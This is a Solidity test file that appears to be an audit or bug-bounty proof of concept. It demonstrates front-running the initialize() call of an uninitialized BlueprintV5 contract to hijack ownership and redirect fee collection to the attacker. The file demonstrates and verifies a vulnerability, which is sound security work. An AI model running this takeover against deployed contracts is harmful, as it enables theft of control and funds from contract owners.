// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

contract Exploit_9009_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        // Simulate a freshly deployed, not-yet-initialized BlueprintV5
        // (the pending proxy deployment window described in the claim).
        BlueprintV5 fresh = new BlueprintV5();
        assertEq(fresh.owner(), address(0), "fresh already owned");

        // Attacker front-runs initialize() to seize ownership.
        bytes memory initData = abi.encodeWithSelector(BlueprintV5.initialize.selector);
        bool ok = _bypass("uninitializedInitialize", address(fresh), initData);
        assertTrue(ok, "initialize bypass failed");

        address hijacker = fresh.owner();
        assertTrue(hijacker != address(0), "no owner after init");
        assertTrue(hijacker != address(this), "deployer still owner");
        _attacker(hijacker);

        // Hijacker redirects fee collection to itself.
        vm.prank(hijacker);
        fresh.setFeeCollectionWalletAddress(hijacker);
        assertEq(fresh.feeCollectionWalletAddress(), hijacker, "fee redirect failed");

        // A second, non-owner account cannot alter payment parameters.
        address second = address(0xB0B2);
        _attacker(second);
        vm.prank(second);
        vm.expectRevert();
        fresh.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}

